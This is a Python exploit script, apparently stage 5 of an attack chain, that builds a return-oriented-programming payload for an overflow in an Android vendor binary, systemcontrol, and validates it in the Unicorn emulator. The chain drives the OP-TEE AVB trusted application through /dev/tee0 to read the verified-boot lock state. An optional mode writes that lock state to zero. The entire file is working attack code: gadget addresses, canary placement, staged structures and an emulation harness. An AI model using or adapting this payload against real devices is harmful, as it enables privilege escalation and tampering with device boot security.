#!/usr/bin/env python3
"""Stage 5 ROP chain builder + Unicorn validation for /vendor/bin/systemcontrol.

After the ISystemControl sysSSMReadNTypes overflow, the ROP chain drives
/dev/tee0 (OP-TEE AVB TA): TEE_IOC_VERSION, TEE_IOC_OPEN_SESSION,
TEE_IOC_INVOKE(READ_LOCK_STATE), then writes the 4-byte result to
/mnt/vendor/param/pq/tee_result.

All payload words are base-relative. Running this file builds the payload and
emulates it in Unicorn against the stock 15640252 systemcontrol binary.
"""
import struct
from pathlib import Path
import os

SC_FILE = Path(os.environ.get("SYSTEMCONTROL_BIN", "trees/vendor/bin/systemcontrol"))

# ---- systemcontrol vaddrs (Thumb entry points carry bit0=1 in the payload) --
POP8_V = 0x32EA4          # pop {r0,r1,r2,r3,r4,r5,r6,pc}
CALL_V = 0x454E2          # blx r3 ; mov r4,r0 ; b 0x45548 ; canary chk ; moveq r0,r4 ; addeq sp,#120 ; popeq {r4,pc}
CALLSP_V = 0x454E0        # add r1,sp,#0xc ; blx r3 ; (same continuation)
POP123_V = 0x58544        # pop {r1,r2,r3,pc}
STORE_R0_V = 0x3137C      # str r0,[r4,#0] ; pop {r4,pc}
LOAD_R0_V = 0x3136A       # ldr r0,[r4,#0] ; cmp r0,#0 ; it ne ; popne {r4,pc}

PLT_IOCTL = 0x5C8C0
PLT_OPEN = 0x5CB30
PLT_WRITE = 0x5DB90
PLT_MEMCPY = 0x5E000
PLT_STACK_CHK_FAIL = 0x5C8A0

# ---- .bss scratch layout (base + 0x7f700 .. base + 0x7f8d8) ---------------
BSS_OFF = 0x7F700
FD_SLOT_OFF = BSS_OFF + 0x00
VERSION_OFF = BSS_OFF + 0x10
BUF1_OFF = BSS_OFF + 0x20
BUF2_OFF = BSS_OFF + 0x30
PATH_TEE_OFF = BSS_OFF + 0x40
PATH_RESULT_OFF = BSS_OFF + 0x50
OPENSESS_OFF = BSS_OFF + 0x80
INVOKE_OFF = BSS_OFF + 0x140

TEE_IOC_VERSION = 0x800CA400
TEE_IOC_OPEN_SESSION = 0x8010A402
TEE_IOC_INVOKE = 0x8010A403
O_RDWR = 2
O_WRONLY_CREAT_TRUNC = 0x241
MODE_0644 = 0x1A4

UUID_AVB = bytes([0x02, 0x3F, 0x8F, 0x1A, 0x29, 0x2A, 0x43, 0x2B,
                  0x8F, 0xC4, 0xDE, 0x84, 0x71, 0x35, 0x80, 0x67])


def tee_blobs(base, mode="read"):
    tee_path = b"\x00/dev/tee0\x00"
    result_path = b"\x00/mnt/vendor/param/pq/tee_result\x00"
    version = bytes(12)
    buf1 = struct.pack("<IIII", base + OPENSESS_OFF, 0, 184, 0)
    buf2 = struct.pack("<IIII", base + INVOKE_OFF, 0, 152, 0)
    opensess = bytearray(184)
    opensess[0:16] = UUID_AVB
    struct.pack_into("<I", opensess, 32, 0)            # clnt_login = TEE_IOCTL_LOGIN_PUBLIC
    struct.pack_into("<I", opensess, 40, 0)            # session (output)
    struct.pack_into("<I", opensess, 44, 0xFFFFFFFF)   # ret
    struct.pack_into("<I", opensess, 52, 4)            # num_params = 4
    invoke = bytearray(152)
    if mode == "read":
        func, attr, a = 2, 2, 0xFFFFFFFF   # TA_AVB_CMD_READ_LOCK_STATE / VALUE_OUTPUT
    elif mode == "write":
        func, attr, a = 3, 1, 0            # TA_AVB_CMD_WRITE_LOCK_STATE / VALUE_INPUT 0
    else:
        raise ValueError(mode)
    struct.pack_into("<IIIIII", invoke, 0, func, 0, 0, 0xFFFFFFFF, 0, 4)
    struct.pack_into("<QQQ", invoke, 24, attr, a, 0)
    return {
        "tee_path": tee_path,
        "result_path": result_path,
        "version": version,
        "buf1": buf1,
        "buf2": buf2,
        "opensess": bytes(opensess),
        "invoke": bytes(invoke),
    }


def build_payload(base, canary, mode="read"):
    global LAST_MARKS
    g = lambda off: base + off
    POP8 = g(POP8_V | 1)
    CALL = g(CALL_V | 1)
    CALLSP = g(CALLSP_V | 1)
    POP123 = g(POP123_V | 1)
    STORE = g(STORE_R0_V | 1)
    LOAD = g(LOAD_R0_V | 1)
    ioctl_plt = g(PLT_IOCTL)
    open_plt = g(PLT_OPEN)
    write_plt = g(PLT_WRITE)
    memcpy_plt = g(PLT_MEMCPY)
    fd_slot = g(FD_SLOT_OFF)
    version = g(VERSION_OFF)
    buf1 = g(BUF1_OFF)
    buf2 = g(BUF2_OFF)
    path_tee = g(PATH_TEE_OFF)
    path_result = g(PATH_RESULT_OFF)
    opensess = g(OPENSESS_OFF)
    invoke = g(INVOKE_OFF)

    blobs = tee_blobs(base, mode=mode)
    p = bytearray()
    off = 0
    marks = {}

    def ensure(n):
        nonlocal off
        if len(p) < off + n:
            p.extend(b"\x00" * (off + n - len(p)))

    def w32(o, v):
        struct.pack_into("<I", p, o, v & 0xFFFFFFFF)

    def put_bytes(o, b):
        p[o:o + len(b)] = b

    def emit_pop8(r0, r1, r2, r3, pc, r4=0, r5=0, r6=0):
        nonlocal off
        ensure(32)
        for i, v in enumerate([r0, r1, r2, r3, r4, r5, r6, pc]):
            w32(off + 4 * i, v)
        off += 32

    def emit_pop123(r1, r2, r3, pc):
        nonlocal off
        ensure(16)
        for i, v in enumerate([r1, r2, r3, pc]):
            w32(off + 4 * i, v)
        off += 16

    def emit_tail_jump(next_pc):
        """Two words consumed by STORE_R0/LOAD_R0's `pop {r4, pc}`."""
        nonlocal off
        ensure(8)
        w32(off, 0)
        w32(off + 4, next_pc)
        off += 8

    def emit_call_block(out_r4, out_pc, data=None):
        nonlocal off
        E = off
        ensure(128)
        w32(E + 116, canary)
        w32(E + 120, out_r4)
        w32(E + 124, out_pc)
        if data is not None:
            assert len(data) <= 104 and data[0] % 2 == 0
            put_bytes(E + 12, data)
        off += 128
        return E

    # ---- overflow header: payload[0..0xf]; ROP SP=P+0x10 ----------------
    ensure(16)
    w32(0, 0)            # local / r0
    w32(4, canary)
    w32(8, 0)            # r7
    w32(12, POP8)        # PC
    off = 16

    # ---- phase 0: stage structs/strings into .bss via memcpy ------------
    stage = [
        (g(PATH_TEE_OFF), blobs["tee_path"]),
        (g(PATH_RESULT_OFF), blobs["result_path"]),
        (g(VERSION_OFF), blobs["version"]),
        (g(BUF1_OFF), blobs["buf1"]),
        (g(BUF2_OFF), blobs["buf2"]),
        (g(OPENSESS_OFF), blobs["opensess"][:104]),
        (g(OPENSESS_OFF + 104), blobs["opensess"][104:]),
        # invoke blob is staged shifted by one byte (leading 0x00) so that the
        # first source byte is even for CALLSP regardless of func (2 or 3).
        (g(INVOKE_OFF - 1), b"\x00" + blobs["invoke"][:103]),
        (g(INVOKE_OFF - 1 + 104), (b"\x00" + blobs["invoke"])[104:]),
    ]
    for dst, data in stage:
        emit_pop8(dst, 0, len(data), memcpy_plt, CALLSP)
        emit_call_block(0, POP8, data=data)

    # ---- phase 1: open("/dev/tee0", O_RDWR) -> fd -> store ---------------
    marks["runtime_start"] = off
    emit_pop8(path_tee + 1, O_RDWR, 0, open_plt, CALL)
    marks["open_tee_pop8"] = off - 32
    emit_call_block(fd_slot, STORE)
    marks["open_tee_call"] = off - 128
    emit_tail_jump(POP123)
    # ---- TEE_IOC_VERSION (fd still in r0) --------------------------------
    emit_pop123(TEE_IOC_VERSION, version, ioctl_plt, CALL)
    marks["version_pop123"] = off - 16
    emit_call_block(fd_slot, LOAD)
    marks["version_call"] = off - 128
    emit_tail_jump(POP123)
    # ---- TEE_IOC_OPEN_SESSION -------------------------------------------
    emit_pop123(TEE_IOC_OPEN_SESSION, buf1, ioctl_plt, CALL)
    marks["opensess_pop123"] = off - 16
    emit_call_block(0, POP8)     # -> POP8 for session memcpy
    marks["opensess_call"] = off - 128
    # ---- copy session (opensess+40) into invoke+4 ------------------------
    emit_pop8(invoke + 4, opensess + 40, 4, memcpy_plt, CALL)
    marks["session_copy_pop8"] = off - 32
    emit_call_block(fd_slot, LOAD)
    marks["session_copy_call"] = off - 128
    emit_tail_jump(POP123)
    # ---- TEE_IOC_INVOKE func=2 READ_LOCK_STATE ---------------------------
    emit_pop123(TEE_IOC_INVOKE, buf2, ioctl_plt, CALL)
    marks["invoke_pop123"] = off - 16
    emit_call_block(0, POP8)     # -> POP8 for result file open
    marks["invoke_call"] = off - 128
    # ---- open("/mnt/vendor/param/pq/tee_result", 0x241, 0644) -------------
    emit_pop8(path_result + 1, O_WRONLY_CREAT_TRUNC, MODE_0644, open_plt, CALL)
    marks["result_open_pop8"] = off - 32
    emit_call_block(0, POP123)   # r0=fd2, set write args without touching r0
    marks["result_open_call"] = off - 128
    # ---- write(fd2, invoke+32 (param0.a), 4) -----------------------------
    emit_pop123(invoke + 32, 4, write_plt, CALL)
    marks["write_pop123"] = off - 16
    emit_call_block(0, 0x41414141)  # crash after write returns
    marks["write_call"] = off - 128
    marks["end"] = off
    LAST_MARKS = marks

    return bytes(p)


def emulate(base, canary, lock_state=0, mode="read"):
    from unicorn import (Uc, UC_ARCH_ARM, UC_MODE_THUMB, UC_HOOK_CODE,
                         UC_HOOK_MEM_INVALID, UcError)
    from unicorn.arm_const import (UC_ARM_REG_R0, UC_ARM_REG_R1, UC_ARM_REG_R2,
                                   UC_ARM_REG_R3, UC_ARM_REG_R4, UC_ARM_REG_R7,
                                   UC_ARM_REG_SP, UC_ARM_REG_PC, UC_ARM_REG_LR)

    code = SC_FILE.read_bytes()
    payload = build_payload(base, canary, mode=mode)
    uc = Uc(UC_ARCH_ARM, UC_MODE_THUMB)
    uc.mem_map(base, 0x80000)
    uc.mem_write(base + 0x00000, code[0x00000:0x15b44])
    uc.mem_write(base + 0x25b50, code[0x15b50:0x15b50 + 0x384e0])
    uc.mem_write(base + 0x6e040, code[0x4e040:0x4e040 + 0x1474])
    uc.mem_write(base + 0x7f4b4, code[0x4f4b4:0x4f4b4 + 4])

    # stack canary plumbing: systemcontrol's GOT slot 0x6ee70 -> &guard
    GUARD = 0x30000000
    uc.mem_map(GUARD, 0x1000)
    uc.mem_write(base + 0x6ee70, struct.pack("<I", GUARD))
    uc.mem_write(GUARD, struct.pack("<I", canary))

    STACK = 0x20000000
    uc.mem_map(STACK, 0x20000)
    PAY = STACK + 0x8000
    uc.mem_write(PAY, payload)

    uc.reg_write(UC_ARM_REG_SP, PAY + 0x10)
    uc.reg_write(UC_ARM_REG_R0, struct.unpack_from("<I", payload, 0)[0])
    uc.reg_write(UC_ARM_REG_R1, canary)
    uc.reg_write(UC_ARM_REG_R2, canary)
    uc.reg_write(UC_ARM_REG_R7, 0)

    log = {"memcpy": [], "open": [], "ioctl": [], "write": [], "fault": None,
           "stack_chk_fail": False}
    state = {"next_pc": None, "stopped": False}
    hs = [base + PLT_MEMCPY, base + PLT_OPEN, base + PLT_IOCTL,
          base + PLT_WRITE, base + PLT_STACK_CHK_FAIL]

    def cstr(addr, maxn=256):
        out = bytearray()
        for i in range(maxn):
            b = uc.mem_read(addr + i, 1)[0]
            if b == 0:
                break
            out.append(b)
        return bytes(out)

    def finish(ret):
        uc.reg_write(UC_ARM_REG_R0, ret & 0xFFFFFFFF)
        state["next_pc"] = uc.reg_read(UC_ARM_REG_LR)
        uc.emu_stop()

    def hook_memcpy(uc, addr, size, ud):
        dst = uc.reg_read(UC_ARM_REG_R0)
        src = uc.reg_read(UC_ARM_REG_R1)
        n = uc.reg_read(UC_ARM_REG_R2)
        uc.mem_write(dst, bytes(uc.mem_read(src, n)))
        log["memcpy"].append((dst, src, n))
        finish(dst)

    last_fd = {"n": 6}

    def hook_open(uc, addr, size, ud):
        path = cstr(uc.reg_read(UC_ARM_REG_R0))
        flags = uc.reg_read(UC_ARM_REG_R1)
        mode = uc.reg_read(UC_ARM_REG_R2)
        log["open"].append((path, flags, mode))
        if path == b"/dev/tee0":
            last_fd["n"] += 1
            finish(last_fd["n"])
        elif path == b"/mnt/vendor/param/pq/tee_result":
            last_fd["n"] += 1
            finish(last_fd["n"])
        else:
            finish(0xFFFFFFFF)

    def hook_ioctl(uc, addr, size, ud):
        fd = uc.reg_read(UC_ARM_REG_R0)
        req = uc.reg_read(UC_ARM_REG_R1)
        arg = uc.reg_read(UC_ARM_REG_R2)
        entry = {"fd": fd, "req": req, "arg": arg}
        if req == TEE_IOC_VERSION:
            uc.mem_write(arg, struct.pack("<III", 1, 0, 1))  # OP-TEE + GP cap
            entry["set"] = {"impl_id": 1, "gen_caps": 1}
            entry["ret"] = 0
            log["ioctl"].append(entry)
            finish(0)
        elif req == TEE_IOC_OPEN_SESSION:
            buf = bytes(uc.mem_read(arg, 16))
            ptr = struct.unpack_from("<I", buf, 0)[0]
            length = struct.unpack_from("<I", buf, 8)[0]
            entry["ptr"] = ptr
            entry["length"] = length
            structbytes = bytes(uc.mem_read(ptr, min(length, 184)))
            entry["uuid"] = structbytes[0:16]
            entry["clnt_login"] = struct.unpack_from("<I", structbytes, 32)[0]
            entry["num_params"] = struct.unpack_from("<I", structbytes, 52)[0]
            session = 0x1234
            uc.mem_write(ptr + 40, struct.pack("<I", session))
            uc.mem_write(ptr + 44, struct.pack("<I", 0))
            uc.mem_write(ptr + 48, struct.pack("<I", 4))
            entry["session"] = session
            entry["ret"] = 0
            log["ioctl"].append(entry)
            finish(0)
        elif req == TEE_IOC_INVOKE:
            buf = bytes(uc.mem_read(arg, 16))
            ptr = struct.unpack_from("<I", buf, 0)[0]
            length = struct.unpack_from("<I", buf, 8)[0]
            raw = bytes(uc.mem_read(ptr, min(length, 152)))
            func, session, cancel, ret, ret_origin, num_params = struct.unpack_from("<IIIIII", raw, 0)
            attr, a, b, c = struct.unpack_from("<QQQQ", raw, 24)
            entry.update({"ptr": ptr, "length": length, "func": func,
                          "session": session, "num_params": num_params,
                          "attr": attr, "a0": a})
            uc.mem_write(ptr + 12, struct.pack("<I", 0))       # ret
            uc.mem_write(ptr + 16, struct.pack("<I", 4))       # ret_origin
            if func == 2:
                uc.mem_write(ptr + 32, struct.pack("<Q", lock_state))  # params[0].a (READ result)
            entry["ret"] = 0
            log["ioctl"].append(entry)
            finish(0)
        else:
            entry["ret"] = -1
            log["ioctl"].append(entry)
            finish(0xFFFFFFFF)

    def hook_write(uc, addr, size, ud):
        fd = uc.reg_read(UC_ARM_REG_R0)
        buf = uc.reg_read(UC_ARM_REG_R1)
        n = uc.reg_read(UC_ARM_REG_R2)
        data = bytes(uc.mem_read(buf, n))
        log["write"].append((fd, buf, n, data))
        finish(n)

    def hook_chk(uc, addr, size, ud):
        log["stack_chk_fail"] = True
        state["stopped"] = True
        uc.emu_stop()

    def hook_invalid(uc, access, address, size, value, ud):
        log["fault"] = (uc.reg_read(UC_ARM_REG_PC), address, access)
        state["stopped"] = True
        uc.emu_stop()
        return False

    uc.hook_add(UC_HOOK_CODE, hook_memcpy, None, base + PLT_MEMCPY, base + PLT_MEMCPY)
    uc.hook_add(UC_HOOK_CODE, hook_open, None, base + PLT_OPEN, base + PLT_OPEN)
    uc.hook_add(UC_HOOK_CODE, hook_ioctl, None, base + PLT_IOCTL, base + PLT_IOCTL)
    uc.hook_add(UC_HOOK_CODE, hook_write, None, base + PLT_WRITE, base + PLT_WRITE)
    uc.hook_add(UC_HOOK_CODE, hook_chk, None, base + PLT_STACK_CHK_FAIL, base + PLT_STACK_CHK_FAIL)
    uc.hook_add(UC_HOOK_MEM_INVALID, hook_invalid)

    pc = base + (POP8_V | 1)
    steps = 0
    while steps < 400:
        state["next_pc"] = None
        try:
            uc.emu_start(pc, 0, count=2_000_000)
        except UcError as e:
            if log["fault"] is None:
                log["fault"] = ("uc-error", str(e), uc.reg_read(UC_ARM_REG_PC))
            break
        if state["next_pc"] is not None:
            pc = state["next_pc"]
            steps += 1
            continue
        break
    return payload, log, uc


if __name__ == "__main__":
    BASE = 0x10000000
    CANARY = 0xEED7F7BD
    payload = build_payload(BASE, CANARY)
    print(f"payload len = {len(payload)} (0x{len(payload):x})")
    print("marks:", {k: hex(v) for k, v in LAST_MARKS.items()})
    payload2, log, uc = emulate(BASE, CANARY, lock_state=0, mode="read")
    print("memcpy calls:", len(log["memcpy"]))
    for m in log["memcpy"]:
        print(f"  memcpy dst={m[0]:#x} src(SP?)={m[1]:#x} n={m[2]}")
    print("open calls:")
    for o in log["open"]:
        print("  ", o)
    print("ioctl calls:")
    for io in log["ioctl"]:
        print("  ", {k: (hex(v) if isinstance(v, int) and v > 0xffff else v) for k, v in io.items()})
    print("write calls:", log["write"])
    print("fault:", log["fault"])
    print("stack_chk_fail:", log["stack_chk_fail"])